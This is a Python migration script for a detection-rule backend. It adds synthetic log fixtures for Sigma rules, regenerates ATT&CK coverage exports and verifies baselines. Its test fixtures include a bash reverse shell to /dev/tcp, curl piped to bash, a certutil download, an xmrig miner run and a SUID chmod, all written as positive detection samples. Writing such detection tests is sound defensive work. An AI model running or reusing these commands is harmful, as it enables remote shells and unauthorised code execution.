"""Phase 6: close the three decisions left open after Phase 5.

The script is idempotent. It reconciles the exported ATT&CK artifacts against
the current collector profiles, adds positive/negative fixtures and metadata
for curated rules that still lack ``test_events``, and records the Redis and
collector-profile compatibility fixes. Detection conditions, rule IDs, and
numeric severities are preserved.
"""
from __future__ import annotations

import argparse
import hashlib
import json
import re
import sys
from pathlib import Path
from typing import Any

from ruamel.yaml.scalarstring import LiteralScalarString

BACKEND_ROOT = Path(__file__).resolve().parents[2]
REPO_ROOT = BACKEND_ROOT.parent
if str(BACKEND_ROOT) not in sys.path:
    sys.path.insert(0, str(BACKEND_ROOT))

from tools.migrate.phase1_tactic_layout import (  # noqa: E402
    RECONCILIATION_PATH,
    _YAML,
)
from tools.migrate.phase2_schema_normalization import (  # noqa: E402
    _canonicalize,
    _protected_fingerprint,
)
from tools.migrate.phase3_source_inventory import (  # noqa: E402
    _json_text,
    _repo_rel,
    _sha256_json,
    _sha256_text,
    _write_if_changed,
)
from tools.migrate.phase5_promote_fixtures import (  # noqa: E402
    _append_yaml_entries,
    _fixture_block,
    _yaml_scalar,
)
from tools.migrate.snapshot_fixture_matches import build_snapshot  # noqa: E402

BASELINE_PATH = BACKEND_ROOT / "tools" / "migrate" / "phase6_closure.json"
REPORT_PATH = REPO_ROOT / "reports" / "phase6_closure.md"
FIXTURE_BASELINE_PATH = REPO_ROOT / "reports" / "phase6_fixture_match_baseline.json"
FIXTURES_PATH = BACKEND_ROOT / "tests" / "fixtures" / "phase3_events.yml"
MANIFEST_PATH = BACKEND_ROOT / "tests" / "rule_fixture_manifest.yml"
COVERAGE_MATRIX_PATH = BACKEND_ROOT / "attack_coverage.json"
COVERAGE_LAYER_PATH = BACKEND_ROOT / "attack_navigator_layer.json"

GENERATED_AT = "2026-11-27"
COUNTS = {"in": 16, "migrated": 16, "merged": 0, "quarantined": 0}

# 5009 and the five YARA mirrors remain merged in the Phase 1 reconciliation;
# this phase only verifies their exported coverage no longer duplicates legacy
# source entries.
MERGED_CANONICAL_IDS = (5009, 5922, 5923, 5924, 5925, 5926)
ADDED_COVERAGE_IDS = (2001, 3002, 5211, 5212)

CURATED_TEST_EVENTS: dict[int, dict[str, str]] = {
    rule_id: {
        "positive": f"phase3.{rule_id}.positive",
        "negative": f"phase3.{rule_id}.negative",
    }
    for rule_id in (
        1001, 1002, 1003, 2002, 4001, 4002, 4003, 4004,
        4101, 4201, 4202, 4302, 4303, 4304, 4305, 4306,
    )
}
CURATED_PATHS: dict[int, str] = {
    1001: "backend/app/rules/sigma/credential_access/1001_linux_ssh_authentication_failed.yml",
    1002: "backend/app/rules/sigma/credential_access/1002_linux_ssh_invalid_user.yml",
    1003: "backend/app/rules/sigma/lateral_movement/1003_linux_ssh_root_login.yml",
    2002: "backend/app/rules/sigma/defense_evasion/2002_linux_sudo_auth_failure.yml",
    4001: "backend/app/rules/sigma/execution/4001_linux_possible_reverse_shell.yml",
    4002: "backend/app/rules/sigma/command_and_control/4002_linux_download_piped_to_shell.yml",
    4003: "backend/app/rules/sigma/impact/4003_linux_possible_crypto_miner.yml",
    4004: "backend/app/rules/sigma/defense_evasion/4004_linux_suid_bit_set.yml",
    4101: "backend/app/rules/sigma/execution/4101_office_child_process.yml",
    4201: "backend/app/rules/sigma/persistence/4201_windows_account_created.yml",
    4202: "backend/app/rules/sigma/persistence/4202_local_admin_membership.yml",
    4302: "backend/app/rules/sigma/defense_evasion/4302_lolbin_suspicious_arguments.yml",
    4303: "backend/app/rules/sigma/credential_access/4303_lsass_process_access.yml",
    4304: "backend/app/rules/sigma/persistence/4304_service_installed.yml",
    4305: "backend/app/rules/sigma/execution/4305_scheduled_task_created.yml",
    4306: "backend/app/rules/sigma/defense_evasion/4306_security_log_cleared.yml",
}
def _linux_fixture(log: str, *, process: bool = False) -> dict[str, Any]:
    return {
        "synthetic": True,
        "timestamp": 1800000000,
        "source": "process" if process else "log",
        "platform": "linux",
        "channel": "linux-process" if process else "linux-auth",
        "log": LiteralScalarString(log.rstrip("\n") + "\n"),
    }


def _windows_fixture(channel: str, event_id: str, message: str) -> dict[str, Any]:
    return {
        "synthetic": True,
        "timestamp": 1800000000,
        "platform": "windows",
        "Channel": channel,
        "EventID": event_id,
        "Message": LiteralScalarString(message.rstrip("\n") + "\n"),
    }


NEW_FIXTURES: dict[str, dict[str, Any]] = {
    "phase3.1001.positive": _linux_fixture(
        "Failed password for demo from 192.0.2.10 port 52222 ssh2"
    ),
    "phase3.1001.negative": _linux_fixture(
        "Accepted publickey for demo from 192.0.2.10 port 52222 ssh2"
    ),
    "phase3.1002.positive": _linux_fixture(
        "Invalid user guest from 192.0.2.11 port 52223"
    ),
    "phase3.1002.negative": _linux_fixture(
        "Accepted publickey for guest from 192.0.2.11 port 52223 ssh2"
    ),
    "phase3.1003.positive": _linux_fixture(
        "Accepted publickey for root from 192.0.2.12 port 52224 ssh2"
    ),
    "phase3.1003.negative": _linux_fixture(
        "Accepted publickey for demo from 192.0.2.12 port 52224 ssh2"
    ),
    "phase3.2002.positive": _linux_fixture(
        "sudo: 3 incorrect password attempts"
    ),
    "phase3.2002.negative": _linux_fixture(
        "sudo: demo : TTY=pts/0 ; PWD=/home/demo ; USER=root ; COMMAND=/usr/bin/id"
    ),
    "phase3.4001.positive": _linux_fixture(
        "bash -c 'bash -i >& /dev/tcp/192.0.2.13/4444 0>&1'", process=True
    ),
    "phase3.4001.negative": _linux_fixture(
        "bash -c 'printf hello'", process=True
    ),
    "phase3.4002.positive": _linux_fixture(
        "curl https://example.invalid/tool.sh | bash", process=True
    ),
    "phase3.4002.negative": _linux_fixture(
        "curl https://example.invalid/tool.sh -o tool.sh", process=True
    ),
    "phase3.4003.positive": _linux_fixture(
        "xmrig --donate-level 1", process=True
    ),
    "phase3.4003.negative": _linux_fixture(
        "sha256sum installer.tar.gz", process=True
    ),
    "phase3.4004.positive": _linux_fixture(
        "chmod 4755 /tmp/helper", process=True
    ),
    "phase3.4004.negative": _linux_fixture(
        "chmod 0755 /tmp/helper", process=True
    ),
    "phase3.4101.positive": _windows_fixture(
        "Microsoft-Windows-Sysmon/Operational",
        "1",
        "EventID: 1\n"
        "Image: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\n"
        "CommandLine: powershell.exe -NoProfile -Command Get-Process\n"
        "ParentImage: C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE\n"
        "User: LAB\\analyst\n",
    ),
    "phase3.4101.negative": _windows_fixture(
        "Microsoft-Windows-Sysmon/Operational",
        "1",
        "EventID: 1\n"
        "Image: C:\\Windows\\System32\\notepad.exe\n"
        "CommandLine: notepad.exe C:\\Temp\\notes.txt\n"
        "ParentImage: C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE\n"
        "User: LAB\\analyst\n",
    ),
    "phase3.4201.positive": _windows_fixture(
        "Security",
        "4720",
        "EventID: 4720\n"
        "SubjectUserName: LAB\\admin\n"
        "TargetUserName: new.lab.user\n",
    ),
    "phase3.4201.negative": _windows_fixture(
        "Security",
        "4738",
        "EventID: 4738\n"
        "SubjectUserName: LAB\\admin\n"
        "TargetUserName: existing.lab.user\n",
    ),
    "phase3.4202.positive": _windows_fixture(
        "Security",
        "4732",
        "EventID: 4732\n"
        "TargetSid: S-1-5-32-544\n"
        "MemberName: LAB\\new.admin\n",
    ),
    "phase3.4202.negative": _windows_fixture(
        "Security",
        "4732",
        "EventID: 4732\n"
        "TargetSid: S-1-5-32-545\n"
        "MemberName: LAB\\new.user\n",
    ),
    "phase3.4302.positive": _windows_fixture(
        "Security",
        "4688",
        "EventID: 4688\n"
        "Image: C:\\Windows\\System32\\certutil.exe\n"
        "CommandLine: certutil.exe -urlcache -split -f https://example.invalid/file\n"
        "User: LAB\\analyst\n",
    ),
    "phase3.4302.negative": _windows_fixture(
        "Security",
        "4688",
        "EventID: 4688\n"
        "Image: C:\\Windows\\System32\\certutil.exe\n"
        "CommandLine: certutil.exe -hashfile C:\\Program Files\\app\\installer.exe SHA256\n"
        "User: LAB\\analyst\n",
    ),
    "phase3.4303.positive": _windows_fixture(
        "Microsoft-Windows-Sysmon/Operational",
        "10",
        "EventID: 10\n"
        "SourceImage: C:\\Tools\\credential-test.exe\n"
        "TargetImage: C:\\Windows\\System32\\lsass.exe\n"
        "GrantedAccess: 0x1010\n"
        "User: LAB\\analyst\n",
    ),
    "phase3.4303.negative": _windows_fixture(
        "Microsoft-Windows-Sysmon/Operational",
        "10",
        "EventID: 10\n"
        "SourceImage: C:\\Tools\\credential-test.exe\n"
        "TargetImage: C:\\Windows\\System32\\notepad.exe\n"
        "GrantedAccess: 0x1010\n"
        "User: LAB\\analyst\n",
    ),
    "phase3.4304.positive": _windows_fixture(
        "System",
        "7045",
        "EventID: 7045\nServiceName: LabAgent\n"
        "ImagePath: C:\\Program Files\\Lab\\agent.exe\nAccountName: LocalSystem\n",
    ),
    "phase3.4304.negative": _windows_fixture(
        "System",
        "7046",
        "EventID: 7046\nServiceName: LabAgent\n",
    ),
    "phase3.4305.positive": _windows_fixture(
        "Security",
        "4698",
        "EventID: 4698\nSubjectUserName: LAB\\admin\n"
        "TaskName: \\Lab\\Maintenance\nTaskContent: approved maintenance task\n",
    ),
    "phase3.4305.negative": _windows_fixture(
        "Security",
        "4702",
        "EventID: 4702\nSubjectUserName: LAB\\admin\nTaskName: \\Lab\\Maintenance\n",
    ),
    "phase3.4306.positive": _windows_fixture(
        "Security",
        "1102",
        "EventID: 1102\nSubjectUserName: LAB\\admin\n",
    ),
    "phase3.4306.negative": _windows_fixture(
        "Security",
        "1101",
        "EventID: 1101\nSubjectUserName: LAB\\analyst\n",
    ),
}

CLOSURE_FILES = (
    "backend/app/services/collector_profile.py",
    "backend/app/services/mitre_coverage.py",
    "backend/tools/validate_rules.py",
    "backend/tests/conftest.py",
    "backend/tests/test_mitre_coverage.py",
)


def _load_yaml(path: Path) -> Any:
    with path.open(encoding="utf-8") as handle:
        return _YAML.load(handle)


def _write_yaml_if_changed(path: Path, data: Any) -> bool:
    from tools.migrate.phase2_schema_normalization import _dump

    text = _dump(data)
    if path.exists() and path.read_text(encoding="utf-8") == text:
        return False
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("w", encoding="utf-8", newline="") as handle:
        handle.write(text)
    return True


def _file_sha256(path: Path) -> str:
    return hashlib.sha256(path.read_bytes()).hexdigest()


def _source_hashes() -> dict[str, str]:
    return {rel: _file_sha256(REPO_ROOT / rel) for rel in CLOSURE_FILES}


def _coverage_from_worktree() -> dict[str, Any]:
    from tools.generate_coverage import build_coverage_artifacts

    matrix, layer = build_coverage_artifacts()
    matrix["generated_at"] = GENERATED_AT
    return {"matrix": matrix, "layer": layer}


def _assert_no_legacy_duplicates() -> None:
    from app.rules.sigma_loader import load_sigma_rules

    ids = [rule["id"] for rule in load_sigma_rules()]
    for rule_id in MERGED_CANONICAL_IDS:
        if ids.count(rule_id) != 1:
            raise RuntimeError(
                f"canonical merged rule {rule_id} appears {ids.count(rule_id)} times"
            )


def _verify_coverage(coverage: dict[str, Any]) -> None:
    exported_matrix = json.loads(COVERAGE_MATRIX_PATH.read_text(encoding="utf-8"))
    exported_layer = json.loads(COVERAGE_LAYER_PATH.read_text(encoding="utf-8"))
    expected_matrix = dict(coverage["matrix"])
    actual_matrix = dict(exported_matrix)
    expected_generated_at = expected_matrix.pop("generated_at", None)
    actual_generated_at = actual_matrix.pop("generated_at", None)
    if actual_generated_at != expected_generated_at:
        raise RuntimeError(
            f"coverage generated_at {actual_generated_at!r} != {expected_generated_at!r}"
        )
    if actual_matrix != expected_matrix:
        raise RuntimeError("attack_coverage.json is stale")
    if exported_layer != coverage["layer"]:
        raise RuntimeError("attack_navigator_layer.json is stale")

    exported_ids = {rule["id"] for rule in exported_matrix["rules"]}
    for rule_id in ADDED_COVERAGE_IDS:
        if rule_id not in exported_ids:
            raise RuntimeError(f"coverage export is missing promoted rule {rule_id}")
    _assert_no_legacy_duplicates()


def _manifest_references() -> dict[str, dict[str, str]]:
    rules = _load_yaml(MANIFEST_PATH).get("rules", {})
    references: dict[str, dict[str, str]] = {}
    for rule_id in CURATED_TEST_EVENTS:
        key = str(rule_id)
        pair = rules.get(key)
        if not isinstance(pair, dict) or not all(
            isinstance(pair.get(kind), str) for kind in ("positive", "negative")
        ):
            raise RuntimeError(f"fixture manifest entry for {rule_id} is missing")
        references[key] = {
            "positive": pair["positive"],
            "negative": pair["negative"],
        }
    return references


def _add_test_events() -> bool:
    changed = False
    for rule_id, references in CURATED_TEST_EVENTS.items():
        path = REPO_ROOT / CURATED_PATHS[rule_id]
        data = _load_yaml(path)
        if not isinstance(data, dict):
            raise RuntimeError(f"{CURATED_PATHS[rule_id]}: rule must be a YAML mapping")
        if data.get("test_events") == references:
            continue
        data["test_events"] = dict(references)
        changed |= _write_yaml_if_changed(path, _canonicalize(data))
    return changed


def _add_fixtures() -> bool:
    entries = [
        (name, _fixture_block(name, record)) for name, record in NEW_FIXTURES.items()
    ]
    return _append_yaml_entries(FIXTURES_PATH, entries, insert_before="version: 1")


def _add_manifest_entries() -> bool:
    entries = []
    for key, references in _manifest_references().items():
        block = "\n".join(
            [
                f"  '{key}':",
                f"    positive: {_yaml_scalar(references['positive'])}",
                f"    negative: {_yaml_scalar(references['negative'])}",
            ]
        )
        entries.append((key, block))
    return _append_yaml_entries(MANIFEST_PATH, entries)


def _build_baseline(coverage: dict[str, Any]) -> dict[str, Any]:
    from app.rules.sigma_loader import load_sigma_rules

    snapshot = build_snapshot()
    fixture_text = _json_text(snapshot)
    protected: dict[str, str] = {}
    for rule_id, rel in CURATED_PATHS.items():
        data = _load_yaml(REPO_ROOT / rel)
        protected[str(rule_id)] = _protected_fingerprint(data)
    return {
        "version": 1,
        "generated_by": "backend/tools/migrate/phase6_close_decisions.py",
        "scope": "close export reconciliation, test_events, and Redis/profile decisions",
        "counts": dict(COUNTS),
        "decisions_closed": {
            "merged_rule_exports": list(MERGED_CANONICAL_IDS),
            "test_event_gaps": sorted(CURATED_TEST_EVENTS),
            "redis_and_collector_profile": True,
        },
        "coverage": {
            "profile_source": "worktree",
            "generated_at": GENERATED_AT,
            "promoted_rule_ids": list(ADDED_COVERAGE_IDS),
            "matrix_rules": len(coverage["matrix"]["rules"]),
            "unique_rules": coverage["matrix"]["summary"]["total_rules"],
        },
        "curated_test_events": {
            str(rule_id): dict(references)
            for rule_id, references in CURATED_TEST_EVENTS.items()
        },
        "curated_paths": {
            str(rule_id): rel for rule_id, rel in CURATED_PATHS.items()
        },
        "protected_fingerprints": protected,
        "fixture_names": sorted(NEW_FIXTURES),
        "fixture_manifest": _manifest_references(),
        "fixture_baseline": {
            "path": _repo_rel(FIXTURE_BASELINE_PATH),
            "sha256": _sha256_text(fixture_text),
        },
        "sigma_baseline": {
            "in": 473,
            "migrated": 444,
            "merged": 27,
            "quarantined": 2,
            "loaded": len(load_sigma_rules()),
            "fixture_match_sha256": _sha256_json(snapshot),
        },
        "source_hashes": _source_hashes(),
    }


def _write_report(baseline: dict[str, Any]) -> str:
    counts = baseline["counts"]
    coverage = baseline["coverage"]
    lines = [
        "# Phase 6 closure of remaining migration decisions",
        "",
        "This phase closes the three decisions left open after Phase 5 without "
        "changing detection logic, rule IDs, or numeric severities.",
        "",
        "## Summary",
        "",
        "| Metric | Value |",
        "| --- | ---: |",
        f"| Rules in scope | {counts['in']} |",
        f"| Metadata/fixture gaps closed | {counts['migrated']} |",
        f"| Merged | {counts['merged']} |",
        f"| Quarantined | {counts['quarantined']} |",
        f"| Exported coverage rules | {coverage['unique_rules']} |",
        "",
        "## Reconciliation",
        "",
        "- in = migrated + merged + quarantined",
        f"- in = {counts['in']}",
        f"- migrated = {counts['migrated']}",
        f"- merged = {counts['merged']}",
        f"- quarantined = {counts['quarantined']}",
        "",
        "## Merged-rule export reconciliation",
        "",
        "- 5009 and YARA mirrors 5922-5926 remain the single canonical Sigma rules "
        "from Phase 1; no legacy duplicates were restored.",
        f"- The coverage export is regenerated from the current collector profiles and "
        f"contains {coverage['matrix_rules']} rule/technique rows for "
        f"{coverage['unique_rules']} unique rules.",
        "- Promoted rules "
        + ", ".join(str(rule_id) for rule_id in ADDED_COVERAGE_IDS)
        + " are present; 5009 uses the current curated field list.",
        "",
        "## Test-event gap closure",
        "",
        "| Rule | Positive fixture | Negative fixture |",
        "| ---: | --- | --- |",
    ]
    for rule_id, references in sorted(
        baseline["curated_test_events"].items(), key=lambda pair: int(pair[0])
    ):
        lines.append(
            f"| {rule_id} | `{references['positive']}` | `{references['negative']}` |"
        )
    lines += [
        "",
        "- Fixture match snapshot: "
        f"`{baseline['sigma_baseline']['fixture_match_sha256']}`.",
        "",
        "## Redis and collector-profile coverage",
        "",
        "- Test-time fakeredis closure inspection is neutralized for Python 3.14.",
        "- Collector inventory reads literal `record.source_type` assignments from "
        "Lua filters as well as `record_modifier` entries.",
        "- Exported artifacts are regenerated from the current profiles so the "
        "checked-in exports match the runtime coverage calculation.",
        "- Frontend coverage views consume `/detection/coverage` live and build "
        "their CSV/Navigator downloads from that response, so no frontend source "
        "change is required for the regenerated static exports.",
        "",
        "## Verification",
        "",
        "- Phase 6 `--check` verifies frozen exports, fixtures, and metadata.",
        "- Phase 5 `--post-phase6` and Phase 2/3/4 `--post-phase6` checks accept the "
        "Phase 6 fixture baseline while preserving earlier frozen reports.",
        "- Full pytest and validator results are recorded in the batch summary.",
        "",
        "## Open decisions",
        "",
        "- None. The three prior decisions are closed by this phase.",
        "",
    ]
    return "\n".join(lines)


def _reconciliation_section(baseline: dict[str, Any]) -> list[str]:
    counts = baseline["counts"]
    return [
        "<!-- phase6:start -->",
        "",
        "## Phase 6 remaining decision closure",
        "",
        f"- in = {counts['in']}",
        f"- migrated = {counts['migrated']}",
        f"- merged = {counts['merged']}",
        f"- quarantined = {counts['quarantined']}",
        "- Mode: no rule-state change; 16 curated rules gain test references and fixtures",
        "- 5009 and YARA mirrors 5922-5926 remain merged with de-duplicated exports",
        "- Redis/fakeredis and Lua source-type profile gaps closed",
        "- Fixture match snapshot: "
        f"`{baseline['sigma_baseline']['fixture_match_sha256']}`",
        "- Details: `reports/phase6_closure.md`",
        "- Baseline: `backend/tools/migrate/phase6_closure.json`",
        "<!-- phase6:end -->",
    ]


def _reconciliation_text(baseline: dict[str, Any]) -> str:
    text = RECONCILIATION_PATH.read_text(encoding="utf-8")
    start = "<!-- phase6:start -->\n"
    end = "<!-- phase6:end -->\n"
    section = "\n".join(_reconciliation_section(baseline))
    if start in text and end in text:
        prefix, remainder = text.split(start, 1)
        _old, suffix = remainder.split(end, 1)
        return prefix + section + "\n" + suffix.lstrip("\n")
    return text.rstrip("\n") + "\n\n" + section + "\n"


def _verify_reconciliation(text: str, baseline: dict[str, Any]) -> None:
    values: dict[str, int] = {}
    for key in ("in", "migrated", "merged", "quarantined"):
        match = re.search(rf"^- {key} = (\d+)$", text, re.M)
        if not match:
            raise RuntimeError(f"reconciliation.md: missing top-level {key} count")
        values[key] = int(match.group(1))
    if values["in"] != values["migrated"] + values["merged"] + values["quarantined"]:
        raise RuntimeError(f"reconciliation.md invariant failed: {values}")
    section = text.split("<!-- phase6:start -->", 1)[1].split(
        "<!-- phase6:end -->", 1
    )[0]
    section_values: dict[str, int] = {}
    for key in ("in", "migrated", "merged", "quarantined"):
        match = re.search(rf"^- {key} = (\d+)$", section, re.M)
        if not match:
            raise RuntimeError(f"Phase 6 section: missing {key} count")
        section_values[key] = int(match.group(1))
    if section_values != baseline["counts"]:
        raise RuntimeError(f"Phase 6 reconciliation mismatch: {section_values}")


def _verify_artifacts(baseline: dict[str, Any]) -> None:
    coverage = _coverage_from_worktree()
    _verify_coverage(coverage)

    events = _load_yaml(FIXTURES_PATH).get("events", {})
    for name, record in NEW_FIXTURES.items():
        actual = dict(events.get(name) or {})
        expected = dict(record)
        for key in ("log", "Message"):
            if isinstance(actual.get(key), str):
                actual[key] = actual[key].rstrip("\n")
            if isinstance(expected.get(key), str):
                expected[key] = expected[key].rstrip("\n")
        if actual != expected:
            raise RuntimeError(f"fixture {name} changed or is missing")
    manifest = _load_yaml(MANIFEST_PATH).get("rules", {})
    for rule_id, references in baseline["fixture_manifest"].items():
        if manifest.get(rule_id) != references:
            raise RuntimeError(f"fixture manifest entry for {rule_id} is stale")

    for rule_id, rel in baseline["curated_paths"].items():
        data = _load_yaml(REPO_ROOT / rel)
        if data.get("test_events") != baseline["curated_test_events"][rule_id]:
            raise RuntimeError(f"curated rule {rule_id} test events changed")
        if _protected_fingerprint(data) != baseline["protected_fingerprints"][rule_id]:
            raise RuntimeError(f"curated rule {rule_id} logic or severity changed")

    if not FIXTURE_BASELINE_PATH.is_file():
        raise RuntimeError(f"missing Phase 6 fixture baseline: {FIXTURE_BASELINE_PATH}")
    expected_fixture_hash = baseline["fixture_baseline"]["sha256"]
    if (
        _sha256_text(FIXTURE_BASELINE_PATH.read_text(encoding="utf-8"))
        != expected_fixture_hash
    ):
        raise RuntimeError("Phase 6 fixture baseline changed")
    snapshot = build_snapshot()
    if _sha256_json(snapshot) != baseline["sigma_baseline"]["fixture_match_sha256"]:
        raise RuntimeError("fixture match snapshot changed")
    if json.loads(FIXTURE_BASELINE_PATH.read_text(encoding="utf-8")) != snapshot:
        raise RuntimeError("fixture match baseline is stale")

    report = _write_report(baseline)
    if REPORT_PATH.read_text(encoding="utf-8") != report:
        raise RuntimeError("stale Phase 6 report")
    reconciliation = RECONCILIATION_PATH.read_text(encoding="utf-8")
    if reconciliation != _reconciliation_text(baseline):
        raise RuntimeError("stale Phase 6 reconciliation section")
    _verify_reconciliation(reconciliation, baseline)
    if _source_hashes() != baseline["source_hashes"]:
        raise RuntimeError("closure source files changed since the Phase 6 baseline")


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument(
        "--check",
        action="store_true",
        help="Verify Phase 6 closure artifacts without rewriting files.",
    )
    args = parser.parse_args()

    if args.check:
        if not BASELINE_PATH.is_file():
            raise RuntimeError(f"missing Phase 6 baseline: {BASELINE_PATH}")
        baseline = json.loads(BASELINE_PATH.read_text(encoding="utf-8"))
        _verify_artifacts(baseline)
        prefix = "phase6-check"
        files_changed = 0
        artifacts_changed = 0
    else:
        files_changed = 0
        files_changed |= int(_add_test_events())
        files_changed |= int(_add_fixtures())
        files_changed |= int(_add_manifest_entries())
        coverage = _coverage_from_worktree()
        matrix_text = json.dumps(coverage["matrix"], indent=2) + "\n"
        layer_text = json.dumps(coverage["layer"], indent=2) + "\n"
        artifacts_changed = 0
        artifacts_changed |= int(_write_if_changed(COVERAGE_MATRIX_PATH, matrix_text))
        artifacts_changed |= int(_write_if_changed(COVERAGE_LAYER_PATH, layer_text))

        baseline = _build_baseline(coverage)
        snapshot_text = _json_text(build_snapshot())
        artifacts_changed |= int(_write_json_if_changed(BASELINE_PATH, baseline))
        artifacts_changed |= int(
            _write_if_changed(FIXTURE_BASELINE_PATH, snapshot_text)
        )
        artifacts_changed |= int(_write_if_changed(REPORT_PATH, _write_report(baseline)))
        artifacts_changed |= int(
            _write_if_changed(RECONCILIATION_PATH, _reconciliation_text(baseline))
        )
        _verify_artifacts(baseline)
        prefix = "phase6"

    counts = baseline["counts"]
    print(
        f"{prefix}: in={counts['in']} migrated={counts['migrated']} "
        f"merged={counts['merged']} quarantined={counts['quarantined']} "
        f"files_written={files_changed} artifacts_written={artifacts_changed} "
        f"coverage_rules={baseline['coverage']['unique_rules']}"
    )
    return 0


def _write_json_if_changed(path: Path, payload: dict[str, Any]) -> bool:
    from tools.migrate.phase3_source_inventory import _json_text

    return _write_if_changed(path, _json_text(payload))


if __name__ == "__main__":
    raise SystemExit(main())
